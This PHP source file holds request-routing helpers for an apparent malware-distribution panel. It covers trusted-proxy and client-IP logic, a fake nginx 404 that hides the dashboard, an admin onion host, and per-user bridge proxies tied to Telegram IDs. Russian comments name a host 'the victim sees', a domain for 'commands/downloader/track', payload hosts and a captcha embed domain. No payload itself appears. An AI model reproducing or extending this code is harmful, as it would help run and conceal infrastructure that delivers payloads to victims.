<?php
// http. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
function is_dashboard_request(): bool {
    if (defined('ALLOW_DASHBOARD_ACCESS') && ALLOW_DASHBOARD_ACCESS) return true;
    $uri = parse_url($_SERVER['REQUEST_URI'] ?? '', PHP_URL_PATH) ?: '';
    return (bool)preg_match('#^/' . preg_quote(trim(DASHBOARD_SLUG, '/'), '#') . '/?$#', $uri);
}



function is_stats_api_request(): bool {
    if (defined('ALLOW_STATS_API') && ALLOW_STATS_API) return true;
    $uri = parse_url($_SERVER['REQUEST_URI'] ?? '', PHP_URL_PATH) ?: '';
    $slug = preg_quote(trim(DASHBOARD_SLUG, '/'), '#');
    return (bool)preg_match('#^/' . $slug . '/stats/?$#', $uri);
}



function dash_request_is_https(): bool {
    return request_is_secure();
}



function dash_security_headers(): void {
    header_remove('X-Powered-By');
    header('X-Frame-Options: DENY');
    header('X-Content-Type-Options: nosniff');
    header('Referrer-Policy: same-origin');
    header('X-Robots-Tag: noindex, nofollow, noarchive');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('Pragma: no-cache');
}



function dash_boot_session(): void {
    if (session_status() === PHP_SESSION_ACTIVE) {
        dash_session_bind_check();
        return;
    }
    $secure = dash_request_is_https();
    $path = dashboard_path();
    if (PHP_VERSION_ID >= 70300) {
        session_set_cookie_params([
            'lifetime' => 0,
            'path' => $path,
            'secure' => $secure,
            'httponly' => true,
            'samesite' => 'Strict',
        ]);
    } else {
        session_set_cookie_params(0, $path . '; SameSite=Strict', '', $secure, true);
    }
    session_name('sid');
    session_start();
    dash_session_bind_check();
}



function dash_public_base_url(): string {
    $https = request_is_secure();
    $host = '';
    if (request_via_user_bridge()) {
        $host = request_header_host((string)($_SERVER['HTTP_X_FORWARDED_HOST'] ?? ''));
    }
    if ($host === '') {
        $host = request_header_host((string)($_SERVER['HTTP_HOST'] ?? ''));
    }
    if ($host === '') {
        return '';
    }
    return ($https ? 'https' : 'http') . '://' . $host;
}



function dash_enforce_proxy_access(): void {
    $peer = function_exists('get_direct_remote_addr') ? get_direct_remote_addr() : '';
    if (function_exists('panel_request_is_admin_onion') && panel_request_is_admin_onion()) {
        $ok = function_exists('panel_dash_proxy_peers') ? panel_dash_proxy_peers() : ['127.0.0.1', '::1'];
        if (in_array($peer, $ok, true)) {
            return;
        }
        panel_http_gone();
    }
    $allowed = dash_proxy_ips();
    if (!$allowed) {
        return;
    }
    $remote = get_direct_remote_addr();
    foreach ($allowed as $ip) {
        if ($ip === $remote) {
            return;
        }
    }
    panel_http_gone();
}



function dash_enforce_admin_host(?PDO $pdo = null): void {
    if (panel_host_allows_dashboard($pdo)) {
        return;
    }
    panel_http_gone();
}



function panel_http_gone(): void {
    if (!headers_sent()) {
        header_remove('X-Powered-By');
        http_response_code(404);
        header('Content-Type: text/html; charset=utf-8');
        header('Cache-Control: no-store');
        header('X-Content-Type-Options: nosniff');
        header('X-Robots-Tag: noindex, nofollow');
    }
    echo '<!DOCTYPE html><html><head><title>404 Not Found</title></head><body><center><h1>404 Not Found</h1></center><hr><center>nginx</center></body></html>';
    exit;
}



function known_user_bridge_ips(?PDO $pdo = null): array {
    static $memo = null;
    if (is_array($memo)) {
        return $memo;
    }
    $file = CFMD_ROOT . '/storage/.bridge_proxy_ips';
    if (is_file($file) && (time() - (int)filemtime($file)) < 90) {
        $j = json_decode((string)@file_get_contents($file), true);
        if (is_array($j)) {
            $memo = [];
            foreach ($j as $ip) {
                $ip = trim((string)$ip);
                if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
                    $memo[] = $ip;
                }
            }
            return $memo;
        }
    }
    $set = [];
    foreach (function_exists('dash_proxy_ips') ? dash_proxy_ips() : [] as $ip) {
        $ip = trim((string)$ip);
        if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
            $set[$ip] = true;
        }
    }
    try {
        $pdo = $pdo ?? (function_exists('open_stats_pdo') ? open_stats_pdo(false) : null);
        if ($pdo instanceof PDO) {
            if (function_exists('dash_meta_get')) {
                $rawPanel = dash_meta_get($pdo, 'panel_bridge_ips');
                $listPanel = function_exists('bot_parse_discovery_proxy_ips')
                    ? bot_parse_discovery_proxy_ips($rawPanel)
                    : [];
                foreach ($listPanel as $ip) {
                    $ip = trim((string)$ip);
                    if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
                        $set[$ip] = true;
                    }
                }
            }
            foreach (['SELECT bridge_proxy_ips FROM dash_users WHERE COALESCE(bridge_proxy_ips,\'\') NOT IN (\'\',\'[]\')',
                      'SELECT discovery_proxy_ips FROM bots WHERE COALESCE(discovery_proxy_ips,\'\') NOT IN (\'\',\'[]\')'] as $sql) {
                try {
                    $rows = $pdo->query($sql);
                    if (!$rows) {
                        continue;
                    }
                    foreach ($rows as $row) {
                        $raw = (string)(is_array($row) ? reset($row) : $row);
                        $list = function_exists('bot_parse_discovery_proxy_ips')
                            ? bot_parse_discovery_proxy_ips($raw)
                            : [];
                        foreach ($list as $ip) {
                            $ip = trim((string)$ip);
                            if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
                                $set[$ip] = true;
                            }
                        }
                    }
                } catch (Throwable $e) {
                }
            }
        }
    } catch (Throwable $e) {
    }
    $memo = array_keys($set);
    if (!is_dir(CFMD_ROOT . '/storage')) {
        @mkdir(CFMD_ROOT . '/storage', 0755, true);
    }
    @file_put_contents($file, json_encode(array_values($memo)));
    return $memo;
}



function known_user_bridge_ips_invalidate(): void {
    @unlink(CFMD_ROOT . '/storage/.bridge_proxy_ips');
}



/** Cloudflare edges, https://www.cloudflare.com/ips-v4 and ips-v6. */
function cfmd_cloudflare_cidrs(): array {
    return [
        '173.245.48.0/20',
        '103.21.244.0/22',
        '103.22.200.0/22',
        '103.31.4.0/22',
        '141.101.64.0/18',
        '108.162.192.0/18',
        '190.93.240.0/20',
        '188.114.96.0/20',
        '197.234.240.0/22',
        '198.41.128.0/17',
        '162.158.0.0/15',
        '104.16.0.0/13',
        '104.24.0.0/14',
        '172.64.0.0/13',
        '131.0.72.0/22',
        '2400:cb00::/32',
        '2606:4700::/32',
        '2803:f800::/32',
        '2405:b500::/32',
        '2405:8100::/32',
        '2a06:98c0::/29',
        '2c0f:f248::/32',
    ];
}



function cfmd_ip_in_cidr(string $ip, string $cidr): bool {
    $ipBin = @inet_pton($ip);
    if ($ipBin === false) {
        return false;
    }
    if (!str_contains($cidr, '/')) {
        $netBin = @inet_pton($cidr);
        return $netBin !== false && hash_equals($netBin, $ipBin);
    }
    [$net, $bitsRaw] = explode('/', $cidr, 2);
    $netBin = @inet_pton($net);
    if ($netBin === false || strlen($netBin) !== strlen($ipBin)) {
        return false;
    }
    $bits = (int)$bitsRaw;
    $max = strlen($ipBin) * 8;
    if ($bits < 0 || $bits > $max) {
        return false;
    }
    $full = intdiv($bits, 8);
    $rem = $bits % 8;
    if ($full > 0 && substr($ipBin, 0, $full) !== substr($netBin, 0, $full)) {
        return false;
    }
    if ($rem === 0) {
        return true;
    }
    $mask = (0xFF << (8 - $rem)) & 0xFF;
    return (ord($ipBin[$full]) & $mask) === (ord($netBin[$full]) & $mask);
}



function cfmd_ip_is_cloudflare(string $ip): bool {
    $ip = bot_normalize_ip($ip);
    if ($ip === '') {
        return false;
    }
    foreach (cfmd_cloudflare_cidrs() as $cidr) {
        if (cfmd_ip_in_cidr($ip, $cidr)) {
            return true;
        }
    }
    return false;
}



/** Reverse-WG hop middle → panel. Not a public client. */
function cfmd_wg_proxy_cidrs(): array {
    return ['10.88.0.0/24'];
}

function cfmd_ip_is_wg_hop(string $ip): bool {
    $ip = bot_normalize_ip($ip);
    if ($ip === '') {
        return false;
    }
    foreach (cfmd_wg_proxy_cidrs() as $cidr) {
        if (cfmd_ip_in_cidr($ip, $cidr)) {
            return true;
        }
    }
    return false;
}

function cfmd_ip_is_trusted_hop(string $ip): bool {
    $ip = bot_normalize_ip($ip);
    if ($ip === '') {
        return false;
    }
    if (function_exists('bot_is_loopback_addr') && bot_is_loopback_addr($ip)) {
        return true;
    }
    return cfmd_ip_is_wg_hop($ip) || cfmd_ip_is_cloudflare($ip);
}

/** TCP peer is Cloudflare, WG middle, a saved bridge, an explicit DASH_PROXY_IPS hop, or loopback. */
function cfmd_request_peer_is_trusted_proxy(): bool {
    static $result = null;
    static $busy = false;
    if ($result !== null) {
        return $result;
    }
    $remote = bot_normalize_ip(get_direct_remote_addr());
    if ($remote === '') {
        return false;
    }
    if (cfmd_ip_is_trusted_hop($remote)) {
        return ($result = true);
    }
    if ($busy) {
        return false;
    }
    $busy = true;
    $ok = false;
    foreach (dash_proxy_ips() as $ip) {
        if (bot_normalize_ip((string)$ip) === $remote) {
            $ok = true;
            break;
        }
    }
    if (!$ok) {
        foreach (known_user_bridge_ips() as $ip) {
            if (bot_normalize_ip((string)$ip) === $remote) {
                $ok = true;
                break;
            }
        }
    }
    $busy = false;
    return ($result = $ok);
}



function request_via_user_bridge(): bool {
    static $result = null;
    if ($result !== null) {
        return $result;
    }
    $known = known_user_bridge_ips();
    if (!$known) {
        return ($result = false);
    }
    $peer = bot_normalize_ip(get_direct_remote_addr());
    $knownNorm = [];
    foreach ($known as $ip) {
        $n = bot_normalize_ip((string)$ip);
        if ($n !== '') {
            $knownNorm[$n] = true;
        }
    }
    if ($peer !== '' && isset($knownNorm[$peer])) {
        return ($result = true);
    }
    if (cfmd_ip_is_cloudflare($peer)) {
        $cf = bot_normalize_ip(trim(explode(',', (string)($_SERVER['HTTP_CF_CONNECTING_IP'] ?? ''))[0]));
        if ($cf !== '' && isset($knownNorm[$cf])) {
            return ($result = true);
        }
    }
    return ($result = false);
}



function request_header_host(string $raw): string {
    $host = trim(explode(',', $raw)[0]);
    // Убираем только стандартные порты; :8000 и т.п. нужны для php -S и dev.
    if ($host !== '' && str_contains($host, ':') && !str_starts_with($host, '[')) {
        [$name, $port] = explode(':', $host, 2);
        if ($port === '80' || $port === '443') {
            $host = $name;
        }
    }
    return function_exists('panel_domain_normalize') ? panel_domain_normalize($host) : strtolower($host);
}



/** Host который видит жертва: свой домен с VPS, не panel/bridge. */
function request_public_host(): string {
    $direct = request_header_host((string)($_SERVER['HTTP_HOST'] ?? ''));
    $fwd = '';
    if (request_via_user_bridge()) {
        $fwd = request_header_host((string)($_SERVER['HTTP_X_FORWARDED_HOST'] ?? ''));
    }
    $directInternal = $direct !== '' && is_panel_internal_host($direct);
    if ($fwd !== '' && host_usable_for_victim($fwd)) {
        if ($fwd !== $direct && (request_via_user_bridge() || $directInternal)) {
            return $fwd;
        }
    }
    if (host_usable_for_victim($direct)) {
        return $direct;
    }
    return $direct !== '' ? $direct : 'localhost';
}



/** Домен для команд/качалки/track: никогда kind=bridge/admin. */
function victim_public_host(PDO $pdo, string $token): string {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    $cands = [];
    $add = static function (string $h) use (&$cands, $pdo): void {
        $h = panel_domain_normalize($h);
        if (host_usable_for_victim($h, $pdo) && !in_array($h, $cands, true)) {
            $cands[] = $h;
        }
    };
    // Priority: payload-specific hosts FIRST, request host as fallback
    if ($token !== '' && function_exists('stream_command_host')) {
        $add(stream_command_host($pdo, $token, ''));
    }
    $tg = $token !== '' && function_exists('file_owner_tg_id') ? file_owner_tg_id($pdo, $token) : 0;
    if ($tg > 0) {
        if (function_exists('user_payload_host')) {
            $add(user_payload_host($pdo, $tg, ''));
        }
        foreach (function_exists('user_domain_hosts') ? user_domain_hosts($pdo, $tg, 'payload') : [] as $h) {
            $add((string)$h);
        }
        if (function_exists('user_embed_host')) {
            $add(user_embed_host($pdo, $tg, ''));
        }
        foreach (function_exists('user_domain_hosts') ? user_domain_hosts($pdo, $tg, 'embed') : [] as $h) {
            $add((string)$h);
        }
    }
    if (function_exists('panel_payload_host')) {
        $add(panel_payload_host($pdo, ''));
    }
    // Fallback: request host (script/embed domain from captcha)
    $add(request_public_host());
    if ($cands) {
        return $cands[0];
    }
    $req = request_public_host();
    return $req !== '' ? $req : 'localhost';
}



function get_client_ip(): string {
    $peer = bot_normalize_ip(get_direct_remote_addr());
    if (!cfmd_request_peer_is_trusted_proxy()) {
        return $peer;
    }
    $bridgeIps = [];
    foreach (known_user_bridge_ips() as $ip) {
        $n = bot_normalize_ip((string)$ip);
        if ($n !== '') {
            $bridgeIps[$n] = true;
        }
    }
    $pick = static function (string $raw) use ($bridgeIps): string {
        $ip = bot_normalize_ip(trim(explode(',', $raw)[0]));
        if ($ip === '' || isset($bridgeIps[$ip])) {
            return '';
        }
        if (function_exists('cfmd_ip_is_trusted_hop') && cfmd_ip_is_trusted_hop($ip)) {
            return '';
        }
        if (function_exists('cfmd_ip_is_cloudflare') && cfmd_ip_is_cloudflare($ip)) {
            return '';
        }
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
            return '';
        }
        return $ip;
    };
    if (request_via_user_bridge()) {
        foreach (['HTTP_X_CFMD_CLIENT', 'HTTP_CF_CONNECTING_IP', 'HTTP_TRUE_CLIENT_IP', 'HTTP_X_REAL_IP'] as $header) {
            $ip = $pick((string)($_SERVER[$header] ?? ''));
            if ($ip !== '') {
                return $ip;
            }
        }
        $parts = array_reverse(array_map('trim', explode(',', (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? ''))));
        foreach ($parts as $part) {
            $ip = $pick($part);
            if ($ip !== '') {
                return $ip;
            }
        }
        return $peer;
    }
    if (cfmd_ip_is_cloudflare($peer) || cfmd_ip_is_wg_hop($peer) || bot_is_loopback_addr($peer)) {
        foreach (['HTTP_X_CFMD_CLIENT', 'HTTP_CF_CONNECTING_IP', 'HTTP_TRUE_CLIENT_IP', 'HTTP_X_REAL_IP'] as $header) {
            $ip = $pick((string)($_SERVER[$header] ?? ''));
            if ($ip !== '') {
                return $ip;
            }
        }
        $parts = array_reverse(array_map('trim', explode(',', (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? ''))));
        foreach ($parts as $part) {
            $ip = $pick($part);
            if ($ip !== '') {
                return $ip;
            }
        }
        return $peer;
    }
    foreach (['HTTP_X_CFMD_CLIENT', 'HTTP_X_REAL_IP', 'HTTP_X_FORWARDED_FOR'] as $header) {
        $raw = (string)($_SERVER[$header] ?? '');
        $parts = $header === 'HTTP_X_FORWARDED_FOR'
            ? array_reverse(array_map('trim', explode(',', $raw)))
            : [trim(explode(',', $raw)[0])];
        foreach ($parts as $part) {
            $ip = $pick($part);
            if ($ip !== '') {
                return $ip;
            }
        }
    }
    return $peer;
}



function is_private_ip(string $ip): bool {
    if ($ip === '127.0.0.1' || $ip === '::1') return true;
    if (!filter_var($ip, FILTER_VALIDATE_IP)) return false;
    return !filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE);
}



function cfmd_ip_is_public(string $ip): bool {
    $ip = bot_normalize_ip($ip);
    if ($ip === '' || is_private_ip($ip)) {
        return false;
    }
    return (bool)filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE);
}



function cfmd_host_is_public(string $host): bool {
    $host = strtolower(trim($host, "[] \t"));
    if ($host === '' || $host === 'localhost' || str_ends_with($host, '.local') || str_ends_with($host, '.internal')) {
        return false;
    }
    if (filter_var($host, FILTER_VALIDATE_IP)) {
        return cfmd_ip_is_public($host);
    }
    if (!preg_match('/^[a-z0-9.-]+$/', $host) || str_contains($host, '..')) {
        return false;
    }
    $ips = @gethostbynamel($host);
    if (!is_array($ips) || !$ips) {
        return false;
    }
    foreach ($ips as $ip) {
        if (!cfmd_ip_is_public((string)$ip)) {
            return false;
        }
    }
    return true;
}



function cfmd_public_http_url(string $url): bool {
    $parts = parse_url($url);
    if (!is_array($parts)) {
        return false;
    }
    $scheme = strtolower((string)($parts['scheme'] ?? ''));
    if ($scheme !== 'http' && $scheme !== 'https') {
        return false;
    }
    return cfmd_host_is_public((string)($parts['host'] ?? ''));
}



function cfmd_resolve_redirect(string $base, string $location): string {
    $location = trim($location);
    if ($location === '' || preg_match('/[\r\n\0]/', $location)) {
        return '';
    }
    if (preg_match('#^https?://#i', $location)) {
        return $location;
    }
    $p = parse_url($base);
    if (!is_array($p) || empty($p['host'])) {
        return '';
    }
    $scheme = (string)($p['scheme'] ?? 'https');
    $host = (string)$p['host'];
    $port = isset($p['port']) ? (':' . (int)$p['port']) : '';
    if (str_starts_with($location, '//')) {
        return $scheme . ':' . $location;
    }
    if (str_starts_with($location, '/')) {
        return $scheme . '://' . $host . $port . $location;
    }
    $path = (string)($p['path'] ?? '/');
    $dir = rtrim(str_replace('\\', '/', dirname($path)), '/');
    return $scheme . '://' . $host . $port . ($dir === '' ? '' : $dir) . '/' . $location;
}



/** HTTPS за nginx/Cloudflare: PHP часто видит HTTP, хотя снаружи TLS. */
function request_is_secure(): bool {
    if (!empty($_SERVER['HTTPS']) && strtolower((string)$_SERVER['HTTPS']) !== 'off') {
        return true;
    }
    if ((int)($_SERVER['SERVER_PORT'] ?? 0) === 443) {
        return true;
    }
    $peer = bot_normalize_ip(get_direct_remote_addr());
    if (!cfmd_request_peer_is_trusted_proxy()) {
        return false;
    }
    $xfProto = strtolower(trim(explode(',', (string)($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? ''))[0]));
    if ($xfProto === 'https') {
        return true;
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_SSL']) && $_SERVER['HTTP_X_FORWARDED_SSL'] !== 'off') {
        return true;
    }
    $scheme = strtolower(trim((string)($_SERVER['REQUEST_SCHEME'] ?? '')));
    if ($scheme === 'https') {
        return true;
    }
    if (!cfmd_ip_is_cloudflare($peer)) {
        return false;
    }
    if (!empty($_SERVER['HTTP_CF_VISITOR'])) {
        $cf = json_decode((string)$_SERVER['HTTP_CF_VISITOR'], true);
        if (is_array($cf) && strtolower((string)($cf['scheme'] ?? '')) === 'https') {
            return true;
        }
    }
    return !empty($_SERVER['HTTP_CF_CONNECTING_IP']);
}



function request_scheme(): string {
    return request_is_secure() ? 'https' : 'http';
}



function request_origin(): string {
    return request_scheme() . '://' . request_public_host();
}



function request_country_code_fast(): string {
    foreach ([
        'HTTP_CF_IPCOUNTRY',
        'HTTP_X_COUNTRY_CODE',
        'HTTP_X_GEOIP_COUNTRY_CODE',
        'HTTP_GEOIP_COUNTRY_CODE',
        'GEOIP_COUNTRY_CODE',
        'HTTP_CLOUDFRONT_VIEWER_COUNTRY',
        'HTTP_X_APPENGINE_COUNTRY',
        'HTTP_X_VERCEL_IP_COUNTRY',
    ] as $h) {
        $v = strtolower(trim((string)($_SERVER[$h] ?? '')));
        if (strlen($v) === 2 && ctype_alpha($v) && !in_array($v, ['xx', 't1', 'lo'], true)) {
            return $v;
        }
    }
    return '';
}



function user_bridge_proxy_ips_get(PDO $pdo, int $tgId): array {
    if ($tgId <= 0) {
        return [];
    }
    try {
        $st = $pdo->prepare("SELECT bridge_proxy_ips FROM dash_users WHERE tg_id = ? LIMIT 1");
        $st->execute([$tgId]);
        $raw = (string)($st->fetchColumn() ?: '[]');
    } catch (Throwable $e) {
        return [];
    }
    return function_exists('bot_parse_discovery_proxy_ips')
        ? bot_parse_discovery_proxy_ips($raw)
        : [];
}



function user_bridge_proxy_ips_set(PDO $pdo, int $tgId, array $ips): array {
    if ($tgId <= 0) {
        return ['error' => 'no_user'];
    }
    dash_ensure_user_extra_columns($pdo);
    $clean = function_exists('bot_parse_discovery_proxy_ips')
        ? bot_parse_discovery_proxy_ips(implode("\n", $ips))
        : [];
    if ($clean) {
        $clean = array_values(array_filter($clean, static function ($ip) use ($pdo) {
            if (!cfmd_ip_is_public((string)$ip)) {
                return false;
            }
            return !bot_ip_is_panel_owned($pdo, (string)$ip);
        }));
    }
    $enc = function_exists('bot_encode_discovery_proxy_ips')
        ? bot_encode_discovery_proxy_ips($clean)
        : json_encode(array_values($clean));
    try {
        $pdo->prepare("UPDATE dash_users SET bridge_proxy_ips = ? WHERE tg_id = ?")->execute([$enc, $tgId]);
    } catch (Throwable $e) {
        return ['error' => 'db'];
    }
    if (function_exists('known_user_bridge_ips_invalidate')) {
        known_user_bridge_ips_invalidate();
    }
    return ['ok' => 1, 'ips' => $clean];
}



/**
 * Get or lazily generate a per-user bridge install token.
 * Token is 32 hex chars, stored in dash_users.bridge_install_token.
 */
function user_bridge_token(PDO $pdo, int $tgId): string {
    if ($tgId <= 0) return '';
    try {
        $st = $pdo->prepare("SELECT bridge_install_token FROM dash_users WHERE tg_id = ? LIMIT 1");
        $st->execute([$tgId]);
        $tok = (string)($st->fetchColumn() ?: '');
    } catch (Throwable $e) {
        return '';
    }
    if ($tok !== '') return $tok;
    $tok = bin2hex(random_bytes(16));
    try {
        $pdo->prepare("UPDATE dash_users SET bridge_install_token = ? WHERE tg_id = ?")->execute([$tok, $tgId]);
    } catch (Throwable $e) {
        return '';
    }
    return $tok;
}



/**
 * Add a bridge IP to user's bridge_proxy_ips (no duplicates).
 * Returns the updated list.
 */
function user_bridge_proxy_ip_add(PDO $pdo, int $tgId, string $ip): array {
    $ip = trim($ip);
    if (!filter_var($ip, FILTER_VALIDATE_IP)) return [];
    $current = user_bridge_proxy_ips_get($pdo, $tgId);
    if (!in_array($ip, $current, true)) {
        $current[] = $ip;
        user_bridge_proxy_ips_set($pdo, $tgId, $current);
    }
    return $current;
}
